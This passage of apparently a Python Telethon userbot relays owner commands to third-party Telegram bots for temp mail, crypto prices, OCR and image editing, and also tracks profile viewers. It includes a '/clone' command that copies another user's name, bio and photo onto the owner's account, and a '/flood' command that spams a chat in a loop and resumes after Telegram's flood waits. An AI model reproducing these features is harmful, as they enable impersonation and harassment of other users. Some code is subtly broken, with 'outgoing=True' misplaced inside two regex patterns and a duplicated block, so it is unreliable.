                pass

            # Send the full bot response without any filtering
            await client.send_message(event.chat_id, inbox_response)

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Inbox check request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Inbox check failed: {e}")

@client.on(events.NewMessage(pattern=r'^/em\s*$', outgoing=True))
async def handle_em_command(event):
    if not await is_owner(event):
        return

    # Delete command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "📥 Checking existing email...")

    try:
        async with client.conversation("@TempMail_TBot", timeout=60) as conv:
            # Send the exact text message to the bot
            await conv.send_message("My Email 📥")

            await safe_edit(progress_msg, "📥 Request sent, waiting for email data...")

            # Wait for bot response with existing email
            email_response = None
            end_deadline = time.time() + 45  # 45 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this is a valid response with text
                    if m.raw_text:
                        email_response = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not email_response:
                await safe_edit(progress_msg, "❌ Bot didn't respond with email in time.")
                return

            # Delete progress message
            try:
                await progress_msg.delete()
            except Exception:
                pass

            # Send the full bot response without any filtering
            await client.send_message(event.chat_id, email_response)

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Email check request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Email check failed: {e}")

# ====== Crypto price tracking ======
crypto_price_pending = {}  # {chat_id: {"message_id": int, "crypto_name": str}}

# ====== Crypto price tracking ======
crypto_price_pending = {}  # {chat_id: {"message_id": int, "crypto_name": str}}

# ====== Crypto price command (/p) for owner ======
@client.on(events.NewMessage(pattern=r'^/p\s+(.+)$', outgoing=True))
async def handle_crypto_price_command(event):
    if not await is_owner(event):
        return

    crypto_name = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, f"💰 Fetching {crypto_name} price...")

    try:
        async with client.conversation("@CryptoPrice_7Bot", timeout=60) as conv:
            # Send /p command with crypto name to the bot
            command = f"/p {crypto_name}"
            await conv.send_message(command)

            await safe_edit(progress_msg, f"💰 Command sent to bot, waiting for price data...")

            # Wait for bot response
            price_response = None
            end_deadline = time.time() + 45  # 45 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this is a valid price response (has text and possibly buttons)
                    if m.raw_text:
                        price_response = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not price_response:
                await safe_edit(progress_msg, f"❌ Bot didn't respond with price data in time.")
                return

            # Store the message info for refresh functionality
            crypto_price_pending[event.chat_id] = {
                "message_id": price_response.id,
                "crypto_name": crypto_name
            }

            await safe_edit(progress_msg, f"{GREEN} Price data received!\n{'█'*20}\n{CHECK} Sending results...")

            # Delete progress message
            try:
                await progress_msg.delete()
            except Exception:
                pass

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    # Send the price response as reply
                    await client.send_message(
                        reply_msg.chat_id,
                        price_response,
                        reply_to=reply_msg.id
                    )
                except Exception:
                    # Fallback: send normally
                    await client.send_message(event.chat_id, price_response)
            else:
                # Send normally
                await client.send_message(event.chat_id, price_response)

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Crypto price request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Crypto price lookup failed: {e}")

# ====== Crypto price refresh command (/refresh) for owner ======
@client.on(events.NewMessage(pattern=r'^/refresh\s*$', outgoing=True))
async def handle_crypto_refresh_command(event):
    if not await is_owner(event):
        return

    # Check if there's a pending crypto price to refresh
    pending = crypto_price_pending.get(event.chat_id)
    if not pending:
        await event.reply("❌ No crypto price data to refresh. Use `/p <crypto_name>` first.")
        return

    # Delete the /refresh command
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, f"🔄 Refreshing {pending['crypto_name']} price...")

    try:
        # Get the original message from the bot
        try:
            original_msg = await client.get_messages("@CryptoPrice_7Bot", ids=pending["message_id"])
        except Exception as e:
            await safe_edit(progress_msg, f"❌ Could not find original price message: {e}")
            return

        if not original_msg or not getattr(original_msg, "buttons", None):
            await safe_edit(progress_msg, "❌ Original message doesn't have refresh button.")
            return

        await safe_edit(progress_msg, f"🔄 Found message, clicking refresh button...")

        # Store the original text to compare after refresh
        original_text = original_msg.raw_text or ""

        # Click the refresh button
        try:
            buttons = original_msg.buttons
            refresh_clicked = False

            # Look for refresh button (common texts: "Refresh", "🔄", "Update", etc.)
            for row_idx, row in enumerate(buttons):
                for col_idx, btn in enumerate(row):
                    btn_text = getattr(btn, "text", "").lower()
                    if any(keyword in btn_text for keyword in ["refresh", "🔄", "update", "reload"]):
                        await original_msg.click(row_idx, col_idx)
                        refresh_clicked = True
                        break
                if refresh_clicked:
                    break

            if not refresh_clicked:
                # Fallback: click first button if no refresh keyword found
                await original_msg.click(0, 0)

        except Exception as e:
            await safe_edit(progress_msg, f"❌ Failed to click refresh button: {e}")
            return

        await safe_edit(progress_msg, f"🔄 Refresh clicked, waiting for updated data...")

        # Monitor the original message for edits (bot will update the same message)
        updated_message = None
        start_monitor_time = time.time()
        monitor_timeout = 30  # 30 seconds to wait for update

        while time.time() - start_monitor_time < monitor_timeout:
            try:
                # Get the message again to check if it was edited
                current_msg = await client.get_messages("@CryptoPrice_7Bot", ids=pending["message_id"])
                if current_msg and hasattr(current_msg, 'raw_text'):
                    current_text = current_msg.raw_text or ""

                    # Check if the content has changed (indicating refresh worked)
                    if current_text != original_text and len(current_text) > 10:
                        updated_message = current_msg
                        break

                await asyncio.sleep(1)  # Check every second

            except Exception as e:
                print(f"Error monitoring crypto price update: {e}")
                await asyncio.sleep(1)
                continue

        if not updated_message:
            # Fallback: get current state anyway
            try:
                updated_message = await client.get_messages("@CryptoPrice_7Bot", ids=pending["message_id"])
            except Exception:
                await safe_edit(progress_msg, "❌ Could not get refreshed price data.")
                return

        await safe_edit(progress_msg, f"{GREEN} Price refreshed!\n{'█'*20}\n{CHECK} Sending updated data...")

        # Delete progress message
        try:
            await progress_msg.delete()
        except Exception:
            pass

        # Check if this was a reply to someone
        if event.is_reply:
            try:
                reply_msg = await event.get_reply_message()
                # Send the refreshed price response as reply
                await client.send_message(
                    reply_msg.chat_id,
                    updated_message,
                    reply_to=reply_msg.id
                )
            except Exception:
                # Fallback: send normally
                await client.send_message(event.chat_id, updated_message)
        else:
            # Send normally
            await client.send_message(event.chat_id, updated_message)

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Crypto price refresh timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Crypto price refresh failed: {e}")

# ====== Image to Text extraction command (/it) for owner ======
image_to_text_pending = {}  # {chat_id: {"timestamp": float, "original_msg_id": int}}

@client.on(events.NewMessage(pattern=r'^/it\s*$', outgoing=True))
async def handle_image_to_text_command(event):
    if not await is_owner(event):
        return

    # Store the pending request
    image_to_text_pending[event.chat_id] = {
        "timestamp": time.time(),
        "original_msg_id": event.id
    }

    # Ask owner to send the image
    prompt_msg = await event.reply(
        "📸 **Image to Text Extraction**\n\n"
        "📤 Please send the image you want to extract text from.\n"
        "⏰ Waiting for your image... (60 seconds timeout)"
    )

    # Delete the original /it command
    try:
        await event.delete()
    except Exception:
        pass

# ====== Background removal command (/bg) for owner ======
bg_removal_pending = {}  # {chat_id: {"timestamp": float, "original_msg_id": int}}

@client.on(events.NewMessage(pattern=r'^/bg\s*$', outgoing=True))
async def handle_bg_removal_command(event):
    if not await is_owner(event):
        return

    # Store the pending request
    bg_removal_pending[event.chat_id] = {
        "timestamp": time.time(),
        "original_msg_id": event.id
    }

    # Ask owner to send the image
    prompt_msg = await event.reply(
        "🎨 **Background Removal**\n\n"
        "📤 Please send the image you want to remove background from.\n"
        "⏰ Waiting for your image... (60 seconds timeout)"
    )

    # Delete the original /bg command
    try:
        await event.delete()
    except Exception:
        pass

# ====== Image enhancement command (/en) for owner ======
image_enhance_pending = {}  # {chat_id: {"timestamp": float, "original_msg_id": int}}

@client.on(events.NewMessage(pattern=r'^/en\s*$', outgoing=True))
async def handle_image_enhance_command(event):
    if not await is_owner(event):
        return

    # Store the pending request
    image_enhance_pending[event.chat_id] = {
        "timestamp": time.time(),
        "original_msg_id": event.id
    }

    # Ask owner to send the image
    prompt_msg = await event.reply(
        "✨ **Image Enhancement**\n\n"
        "📤 Please send the image you want to enhance.\n"
        "⏰ Waiting for your image... (60 seconds timeout)"
    )

    # Delete the original /en command
    try:
        await event.delete()
    except Exception:
        pass

@client.on(events.NewMessage(outgoing=True))
async def handle_image_for_text_extraction(event):
    """Handle image sent by owner for text extraction"""
    if not await is_owner(event):
        return

    # Check if there's a pending image-to-text request
    pending = image_to_text_pending.get(event.chat_id)
    if not pending:
        return

    # Check if request hasn't expired (60 seconds timeout)
    if time.time() - pending["timestamp"] > 60:
        del image_to_text_pending[event.chat_id]
        return

    # Check if message contains an image
    if not event.message.media:
        return

    media = event.message.media
    is_image = False

    # Check if it's a photo
    if hasattr(media, "photo"):
        is_image = True
    # Check if it's a document with image mime type
    elif hasattr(media, "document"):
        doc = media.document
        if hasattr(doc, "mime_type") and "image" in doc.mime_type:
            is_image = True

    if not is_image:
        return

    # Clear the pending request
    del image_to_text_pending[event.chat_id]

    progress_msg = await event.reply("🔄 Processing image for text extraction...")

    try:
        async with client.conversation("@Tk_Img_bot", timeout=120) as conv:
            # Send the image to the bot
            await conv.send_file(event.message.media)

            await safe_edit(progress_msg, "🔄 Image sent to bot, waiting for language selection...")

            # Wait for language selection response
            language_response = None
            end_deadline = time.time() + 30  # 30 seconds timeout for language selection

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=10)

                    # Check if this message has buttons (language selection)
                    if getattr(m, "buttons", None):
                        language_response = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not language_response:
                await safe_edit(progress_msg, "❌ Bot didn't send language selection in time.")
                return

            await safe_edit(progress_msg, "🔄 Selecting English language...")

            # Click the English language button
            try:
                buttons = language_response.buttons
                english_clicked = False

                # Look for English button
                for row_idx, row in enumerate(buttons):
                    for col_idx, btn in enumerate(row):
                        btn_text = getattr(btn, "text", "").lower()
                        if "english" in btn_text or "en" == btn_text or "🇬🇧" in btn_text or "🇺🇸" in btn_text:
                            await language_response.click(row_idx, col_idx)
                            english_clicked = True
                            break
                    if english_clicked:
                        break

                if not english_clicked:
                    # Fallback: click first button if English not found
                    await language_response.click(0, 0)

            except Exception as e:
                await safe_edit(progress_msg, f"❌ Failed to click English button: {e}")
                return

            # Show colorful progress animation while extracting
            progress_steps = [
                ("🔄 Language selected, extracting text from image", 10),
                ("📖 Processing image content", 30),
                ("🔍 Analyzing text regions", 50),  
                ("📝 Converting to readable text", 70),
                ("✨ Finalizing extraction", 90)
            ]
            
            for step_text, pct in progress_steps:
                color = YELLOW if pct < 67 else GREEN
                await safe_edit(progress_msg, f"{color} {step_text}... {pct}%\n{progress_bar(pct)}")
                await asyncio.sleep(0.6)  # Wait between progress steps

            # Get the updated message content (bot updates the same message with extracted text)
            try:
                # Get the updated language_response message which now contains the extracted text
                updated_msg = await client.get_messages(conv.chat_id, ids=language_response.id)
                
                if updated_msg and updated_msg.raw_text:
                    extracted_text = updated_msg.raw_text
                    
                    # Check if the text actually contains extracted content (not just language selection)
                    if len(extracted_text) > 50 and not getattr(updated_msg, "buttons", None):
                        text_response = updated_msg
                    else:
                        # Fallback: wait a bit more and try again
                        await asyncio.sleep(2)
                        updated_msg = await client.get_messages(conv.chat_id, ids=language_response.id)
                        if updated_msg and updated_msg.raw_text and len(updated_msg.raw_text) > 50:
                            text_response = updated_msg
                        else:
                            text_response = None
                else:
                    text_response = None
                    
            except Exception as e:
                print(f"Error getting updated message: {e}")
                text_response = None

            if not text_response:
                await safe_edit(progress_msg, "❌ Could not extract text from the image.")
                return

            await safe_edit(progress_msg, f"{GREEN} Text extraction completed... 100%\n{progress_bar(100)}\n{CHECK} Sending extracted text...")

            # Send the extracted text to the owner  
            extracted_text = text_response.raw_text or "No text could be extracted from the image."

            # Delete progress message
            try:
                await progress_msg.delete()
            except Exception:
                pass

            # Send the extracted text
            await event.reply(
                f"📝 **Extracted Text:**\n\n{extracted_text}"
            )

            # Delete the image message sent by owner
            try:
                await event.delete()
            except Exception:
                pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Text extraction request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Text extraction failed: {e}")

@client.on(events.NewMessage(outgoing=True))
async def handle_image_for_bg_removal(event):
    """Handle image sent by owner for background removal"""
    if not await is_owner(event):
        return

    # Check if there's a pending bg removal request
    pending = bg_removal_pending.get(event.chat_id)
    if not pending:
        return

    # Check if request hasn't expired (60 seconds timeout)
    if time.time() - pending["timestamp"] > 60:
        del bg_removal_pending[event.chat_id]
        return

    # Check if message contains an image
    if not event.message.media:
        return

    media = event.message.media
    is_image = False

    # Check if it's a photo
    if hasattr(media, "photo"):
        is_image = True
    # Check if it's a document with image mime type
    elif hasattr(media, "document"):
        doc = media.document
        if hasattr(doc, "mime_type") and "image" in doc.mime_type:
            is_image = True

    if not is_image:
        return

    # Clear the pending request
    del bg_removal_pending[event.chat_id]

    progress_msg = await event.reply("✨ Processing background removal...")

    try:
        async with client.conversation("@AR_Background_Remover_Bot", timeout=120) as conv:
            # Send the image to the bot (silently)
            await conv.send_file(event.message.media)

            # Wait for mode selection response (silently)
            mode_response = None
            end_deadline = time.time() + 30

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=10)
                    if getattr(m, "buttons", None):
                        mode_response = m
                        break
                except asyncio.TimeoutError:
                    continue

            if not mode_response:
                await safe_edit(progress_msg, "❌ Service temporarily unavailable.")
                return

            # Click the "BG mode 4" button (silently)
            try:
                buttons = mode_response.buttons
                bg_mode_clicked = False

                for row_idx, row in enumerate(buttons):
                    for col_idx, btn in enumerate(row):
                        btn_text = getattr(btn, "text", "").strip()
                        if "bg mode 4" in btn_text.lower() or "mode 4" in btn_text.lower():
                            await mode_response.click(row_idx, col_idx)
                            bg_mode_clicked = True
                            break
                    if bg_mode_clicked:
                        break

                if not bg_mode_clicked:
                    await safe_edit(progress_msg, "❌ Service error. Please try again.")
                    return

            except Exception as e:
                await safe_edit(progress_msg, "❌ Service error. Please try again.")
                return

            # Wait for the processed image response (silently)
            processed_image = None
            end_deadline = time.time() + 60

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    if getattr(m, "media", None) and m.raw_text:
                        text = m.raw_text or ""
                        if "background removed" in text.lower() and "mode 4" in text.lower():
                            processed_image = m
                            break
                        if "downloadable document" in text.lower():
                            continue

                except asyncio.TimeoutError:
                    continue

            if not processed_image:
                await safe_edit(progress_msg, "❌ Processing timed out. Please try again.")
                return

            # Delete progress message
            try:
                await progress_msg.delete()
            except Exception:
                pass

            # Send only the image to the owner
            await event.reply(file=processed_image.media)

            # Delete the image message sent by owner
            try:
                await event.delete()
            except Exception:
                pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❌ Request timed out. Please try again.")
    except Exception as e:
        await safe_edit(progress_msg, "❌ Service error. Please try again.")

@client.on(events.NewMessage(outgoing=True))
async def handle_image_for_enhancement(event):
    """Handle image sent by owner for enhancement"""
    if not await is_owner(event):
        return

    # Check if there's a pending image enhancement request
    pending = image_enhance_pending.get(event.chat_id)
    if not pending:
        return

    # Check if request hasn't expired (60 seconds timeout)
    if time.time() - pending["timestamp"] > 60:
        del image_enhance_pending[event.chat_id]
        return

    # Check if message contains an image
    if not event.message.media:
        return

    media = event.message.media
    is_image = False

    # Check if it's a photo
    if hasattr(media, "photo"):
        is_image = True
    # Check if it's a document with image mime type
    elif hasattr(media, "document"):
        doc = media.document
        if hasattr(doc, "mime_type") and "image" in doc.mime_type:
            is_image = True

    if not is_image:
        return

    # Clear the pending request
    del image_enhance_pending[event.chat_id]

    progress_msg = await event.reply("✨ Processing image enhancement...")

    try:
        async with client.conversation("@AR_Background_Remover_Bot", timeout=120) as conv:
            # Send the image to the bot (silently)
            await conv.send_file(event.message.media)

            # Wait for mode selection response (silently)
            mode_response = None
            end_deadline = time.time() + 30

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=10)
                    if getattr(m, "buttons", None):
                        mode_response = m
                        break
                except asyncio.TimeoutError:
                    continue

            if not mode_response:
                await safe_edit(progress_msg, "❌ Service temporarily unavailable.")
                return

            # Click the "enhance 6" button (silently)
            try:
                buttons = mode_response.buttons
                enhance_clicked = False

                for row_idx, row in enumerate(buttons):
                    for col_idx, btn in enumerate(row):
                        btn_text = getattr(btn, "text", "").strip()
                        if "enhance 6" in btn_text.lower() or "mode 6" in btn_text.lower():
                            await mode_response.click(row_idx, col_idx)
                            enhance_clicked = True
                            break
                    if enhance_clicked:
                        break

                if not enhance_clicked:
                    await safe_edit(progress_msg, "❌ Service error. Please try again.")
                    return

            except Exception as e:
                await safe_edit(progress_msg, "❌ Service error. Please try again.")
                return

            # Wait for the enhanced image response (silently)
            enhanced_image = None
            end_deadline = time.time() + 60

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    if getattr(m, "media", None) and m.raw_text:
                        text = m.raw_text or ""
                        if "photo enhanced" in text.lower() and "mode 6" in text.lower():
                            enhanced_image = m
                            break
                        if "downloadable document" in text.lower():
                            continue

                except asyncio.TimeoutError:
                    continue

            if not enhanced_image:
                await safe_edit(progress_msg, "❌ Processing timed out. Please try again.")
                return

            # Delete progress message
            try:
                await progress_msg.delete()
            except Exception:
                pass

            # Send only the image to the owner
            await event.reply(file=enhanced_image.media)

            # Delete the image message sent by owner
            try:
                await event.delete()
            except Exception:
                pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❌ Request timed out. Please try again.")
    except Exception as e:
        await safe_edit(progress_msg, "❌ Service error. Please try again.")

# ====== Profile viewers command (/c) ======
@client.on(events.NewMessage(pattern=r'^/c\s*$', outgoing=True))
async def show_profile_viewers(event):
    if not await is_owner(event):
        return

    progress_msg = await event.reply(progress_frame("Loading profile viewers", 0))

    try:
        for pct in (33, 67, 100):
            await asyncio.sleep(ANIM_STEP_DELAY)
            await safe_edit(progress_msg, progress_frame("Loading profile viewers", pct))

        viewers = get_recent_profile_viewers()

        if not viewers:
            await safe_edit(
                progress_msg,
                f"{GREEN} Profile Viewers (Last 12 Hours)\n{'█'*20}{CHECK}\n\n"
                "📭 No profile viewers found in the last 12 hours."
            )
            return

        viewers_text = f"{GREEN} Profile Viewers (Last 12 Hours)\n{'█'*20}{CHECK}\n\n"
        viewers_text += f"👥 **Total Viewers:** {len(viewers)}\n\n"

        for i, viewer in enumerate(viewers, 1):
            name = f"{viewer['first_name']} {viewer['last_name']}".strip() or "Unknown"
            username = viewer['username'] if viewer['username'] != "No username" else "None"
            time_ago = int((time.time() - viewer['timestamp']) / 60)  # minutes ago

            if time_ago < 60:
                time_str = f"{time_ago}m ago"
            else:
                hours_ago = time_ago // 60
                time_str = f"{hours_ago}h ago"

            viewers_text += f"{i}. **{name}**\n"
            viewers_text += f"   🆔 ID: `{viewer['user_id']}`\n"
            viewers_text += f"   👤 Username: @{username}\n"
            viewers_text += f"   ⏰ {time_str}\n\n"

        # Split message if too long
        if len(viewers_text) > 4000:
            viewers_text = viewers_text[:4000] + f"\n\n... and {len(viewers) - 15} more viewers"

        await safe_edit(progress_msg, viewers_text)

    except Exception as e:
        await safe_edit(progress_msg, f"❗ Failed to load profile viewers: {e}")

# ====== Scheduled messages list command ======
@client.on(events.NewMessage(pattern=r'^/sclist\s*$', outgoing=True))
async def list_scheduled_messages(event):
    if not await is_owner(event):
        return

    progress_msg = await event.reply(progress_frame("Loading scheduled messages", 0))

    try:
        for pct in (33, 67, 100):
            await asyncio.sleep(ANIM_STEP_DELAY)
            await safe_edit(progress_msg, progress_frame("Loading scheduled messages", pct))

        scheduled_msgs = load_scheduled_messages()

        if not scheduled_msgs:
            await safe_edit(
                progress_msg,
                f"{GREEN} Scheduled Messages\n{'█'*20}{CHECK}\n\n"
                "📭 No scheduled messages found."
            )
            return

        msgs_text = f"{GREEN} Scheduled Messages\n{'█'*20}{CHECK}\n\n"
        active_count = 0
        used_count = 0

        for uid_str, msg_data in scheduled_msgs.items():
            try:
                user = await client.get_entity(int(uid_str))
                name = f"{getattr(user, 'first_name', '')} {getattr(user, 'last_name', '')}".strip() or "Unknown"
                username = getattr(user, 'username', None)
                username_str = f"@{username}" if username else "No username"

                status = "✅ Active" if not msg_data.get("used") else "❌ Used"
                message_preview = msg_data["message"][:50] + "..." if len(msg_data["message"]) > 50 else msg_data["message"]

                msgs_text += f"**{name}** ({username_str})\n"
                msgs_text += f"   🆔 ID: `{uid_str}`\n"
                msgs_text += f"   📝 Message: {message_preview}\n"
                msgs_text += f"   📊 Status: {status}\n\n"

                if not msg_data.get("used"):
                    active_count += 1
                else:
                    used_count += 1

            except Exception as e:
                msgs_text += f"**Unknown User**\n"
                msgs_text += f"   🆔 ID: `{uid_str}`\n"
                msgs_text += f"   ⚠️ Error: {e}\n\n"

        msgs_text = f"{GREEN} Scheduled Messages ({active_count} active, {used_count} used)\n{'█'*20}{CHECK}\n\n" + msgs_text

        # Split message if too long
        if len(msgs_text) > 4000:
            msgs_text = msgs_text[:4000] + f"\n\n... (showing first entries only)"

        await safe_edit(progress_msg, msgs_text)

    except Exception as e:
        await safe_edit(progress_msg, f"❗ Failed to load scheduled messages: {e}")

# ====== Clear scheduled messages command ======
@client.on(events.NewMessage(pattern=r'^/scclear(?:\s+@?([A-Za-z0-9_]{4,32}, outgoing=True))?\s*$'))
async def clear_scheduled_messages(event):
    if not await is_owner(event):
        return

    username = (event.pattern_match.group(1) or "").strip()

    if username:
        # Clear for specific user
        try:
            user = await client.get_entity(username)
            uid = int(user.id)
            scheduled_msgs = load_scheduled_messages()

            if str(uid) in scheduled_msgs:
                del scheduled_msgs[str(uid)]
                save_scheduled_messages(scheduled_msgs)
                await event.reply(f"✅ Cleared scheduled message for @{username} (ID: {uid}).")
            else:
                await event.reply(f"❌ No scheduled message found for @{username}.")

        except Exception as e:
            await event.reply(f"⚠️ Could not clear scheduled message for @{username}: {e}")
    else:
        # Clear all scheduled messages
        try:
            save_scheduled_messages({})
            await event.reply("✅ All scheduled messages cleared.")
        except Exception as e:
            await event.reply(f"⚠️ Could not clear scheduled messages: {e}")

# ====== Clone command functionality ======
@client.on(events.NewMessage(pattern=r'^/clone(?:\s+@?([A-Za-z0-9_]{4,32}, outgoing=True))?\s*$'))
async def clone_user_profile(event):
    if not await is_owner(event):
        return

    username = (event.pattern_match.group(1) or "").strip()
    target_user = None

    progress_msg = await event.reply(progress_frame("Starting clone process", 0))

    try:
        # Get target user
        if username:
            # Clone by username
            try:
                target_user = await client.get_entity(username)
            except Exception as e:
                await safe_edit(progress_msg, f"{RED} Could not find user @{username}: {e}")
                return
        elif event.is_reply:
            # Clone by reply
            try:
                reply = await event.get_reply_message()
                if reply and reply.sender_id:
                    target_user = await client.get_entity(reply.sender_id)
            except Exception as e:
                await safe_edit(progress_msg, f"{RED} Could not get user from reply: {e}")
                return

        if not target_user:
            await safe_edit(progress_msg, f"{RED} Please specify a user by replying to their message or using: /clone @username")
            return

        # Check if target is a bot
        if getattr(target_user, 'bot', False):
            await safe_edit(progress_msg, f"{RED} Cannot clone bot profiles!")
            return

        await safe_edit(progress_msg, progress_frame("Fetching target profile", 25))

        # Get target user details with better error handling
        target_first_name = getattr(target_user, 'first_name', '') or ''
        target_last_name = getattr(target_user, 'last_name', '') or ''

        if not target_first_name:
            target_first_name = getattr(target_user, 'username', 'User') or 'User'

        # Get target bio with proper error handling
        target_bio = ''
        try:
            full_user = await client(functions.users.GetFullUserRequest(target_user))
            target_bio = getattr(full_user.full_user, 'about', '') or ''
        except Exception as e:
            print(f"Could not get bio: {e}")
            target_bio = ''

        await safe_edit(progress_msg, progress_frame("Downloading profile photo", 50))

        # Download target's profile photo with better error handling
        profile_photo_path = None
        try:
            photos = await client.get_profile_photos(target_user, limit=1)
            if photos:
                # Create a unique filename for the photo
                photo_filename = f"temp_profile_{target_user.id}_{int(time.time())}.jpg"
                profile_photo_path = await client.download_media(photos[0], file=photo_filename)
                print(f"Downloaded profile photo: {profile_photo_path}")
        except Exception as e:
            print(f"Could not download profile photo: {e}")
            profile_photo_path = None

        await safe_edit(progress_msg, progress_frame("Updating profile name", 70))

        # Update our profile name with better error handling
        try:
            await client(functions.account.UpdateProfileRequest(
                first_name=target_first_name[:64],  # Telegram limits first name to 64 chars
                last_name=target_last_name[:64] if target_last_name else ''  # Last name also 64 chars
            ))
            print(f"Updated name to: {target_first_name} {target_last_name}")
        except Exception as e:
            print(f"Failed to update name: {e}")
            await safe_edit(progress_msg, f"{RED} Failed to update name: {e}")
            return

        await safe_edit(progress_msg, progress_frame("Updating bio", 85))

        # Update bio with better error handling
        try:
            if target_bio:
                await client(functions.account.UpdateProfileRequest(
                    about=target_bio[:70]  # Telegram bio limit is 70 chars
                ))
                print(f"Updated bio to: {target_bio[:50]}...")
        except Exception as e:
            print(f"Failed to update bio: {e}")

        # Update profile photo with better error handling
        photo_updated = False
        if profile_photo_path and os.path.exists(profile_photo_path):
            await safe_edit(progress_msg, progress_frame("Updating profile photo", 95))
            try:
                # Upload the photo file
                uploaded_file = await client.upload_file(profile_photo_path)
                await client(functions.photos.UploadProfilePhotoRequest(file=uploaded_file))
                photo_updated = True
                print("Profile photo updated successfully")
            except Exception as e:
                print(f"Failed to update profile photo: {e}")

            # Clean up downloaded photo
            try:
                os.remove(profile_photo_path)
                print(f"Cleaned up temp file: {profile_photo_path}")
            except Exception as e:
                print(f"Failed to clean up temp file: {e}")

        await safe_edit(progress_msg, progress_frame("Clone completed", 100))
        await asyncio.sleep(1)

        target_display_name = f"{target_first_name} {target_last_name}".strip()
        success_msg = (
            f"{GREEN} Profile Clone Completed!\n{'█'*20}{CHECK}\n\n"
            f"🎭 **Cloned from:** {target_display_name}\n"
            f"👤 **Target Username:** @{getattr(target_user, 'username', 'None')}\n"
            f"🆔 **Target User ID:** `{target_user.id}`\n"
            f"📝 **Bio Updated:** {'✅ Yes' if target_bio else '❌ No bio found'}\n"
            f"📸 **Photo Updated:** {'✅ Yes' if photo_updated else '❌ No photo found'}\n\n"
            f"⚠️ **Note:** Your username remains unchanged for security."
        )

        await safe_edit(progress_msg, success_msg)

    except Exception as e:
        error_msg = f"❗ Clone process failed: {str(e)[:100]}..."
        await safe_edit(progress_msg, error_msg)
        print(f"Clone command error: {e}")

# ====== Key generation for YouTube (owner only) ======
@client.on(events.NewMessage(pattern=r'^(?:/key|key)\s*$', outgoing=True))
async def generate_user_key(event):
    # Owner check; fallback to OWNER_USERNAME if not the configured owner_id
    if not await is_owner(event):
        sender = await event.get_sender()
        if (getattr(sender, "username", "") or "").lower() != OWNER_USERNAME.lower():
            return

    if not event.is_reply:
        await event.reply("Reply to a user's message who needs a download key.")
        return

    reply = await event.get_reply_message()
    target = await reply.get_sender()
    uid = getattr(target, "id", None)
    if not uid:
        await event.reply("❌ Could not identify the target user.")
        return

    keys = load_ytkeys()
    keys = clean_expired_ytkeys(keys)
    save_ytkeys(keys)
    rec = keys.get(str(uid))

    if rec and not rec.get("used"):
        await event.reply(f"🟨 Existing key: `{rec['key']}` still valid for user.")
        save_ytkeys(keys)
        return

    key = generate_ytkey()
    keys[str(uid)] = {"key": key, "used": False, "ts": time.time()}
    save_ytkeys(keys)

    progress_msg = await event.reply(progress_frame("Generating key", 0))

    try:
        for pct in (33, 67, 100):
            await asyncio.sleep(ANIM_STEP_DELAY)
            await safe_edit(progress_msg, progress_frame("Generating key", pct))

        await safe_edit(
            progress_msg,
            f"🟩 Download key for user `{uid}`:\n\n`{key}`\n\n⏳ Tell them to send their YouTube or Instagram link plus this key!"
        )
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Key generation failed: {e}")

# ====== Flood feature variables ======
flood_tasks = {}  # {chat_id: {"task": asyncio.Task, "message": str, "count": int}}

# ====== Flood command (/flood) for owner ======
@client.on(events.NewMessage(pattern=r'^/flood\s+(.+)$', outgoing=True))
async def handle_flood_command(event):
    if not await is_owner(event):
        return

    flood_message = event.pattern_match.group(1).strip()
    chat_id = event.chat_id

    # Check if flood is already running in this chat
    if chat_id in flood_tasks:
        await event.reply("⚠️ **Flood already running in this chat!**\n\nUse `/stop` to stop it first.")
        return

    # Delete the flood command
    try:
        await event.delete()
    except Exception:
        pass

    # Send confirmation
    confirmation = await client.send_message(
        chat_id,
        f"🌊 **FLOOD MODE ACTIVATED**\n\n"
        f"📝 **Message:** {flood_message[:100]}{'...' if len(flood_message) > 100 else ''}\n"
        f"🔄 **Status:** Sending continuously...\n\n"
        f"⚠️ **Use `/stop` to stop flooding**"
    )

    # Create flood task
    async def flood_loop():
        count = 0
        try:
            while chat_id in flood_tasks:
                try:
                    await client.send_message(chat_id, flood_message)
                    count += 1
                    flood_tasks[chat_id]["count"] = count

                    # Update confirmation message every 10 messages
                    if count % 10 == 0:
                        try:
                            await confirmation.edit(
                                f"🌊 **FLOOD MODE ACTIVE**\n\n"
                                f"📝 **Message:** {flood_message[:100]}{'...' if len(flood_message) > 100 else ''}\n"
                                f"📊 **Sent:** {count} messages\n"
                                f"🔄 **Status:** Flooding...\n\n"
                                f"⚠️ **Use `/stop` to stop flooding**"
                            )
                        except Exception:
                            pass

                    await asyncio.sleep(0.5)  # Small delay to avoid flood errors

                except errors.FloodWaitError as e:
                    # Handle Telegram flood wait
                    try:
                        await confirmation.edit(
                            f"⏸️ **FLOOD PAUSED**\n\n"
                            f"📊 **Messages sent:** {count}\n"
                            f"⏰ **Waiting:** {e.seconds} seconds...\n\n"
                            f"⚠️ **Use `/stop` to stop flooding**"
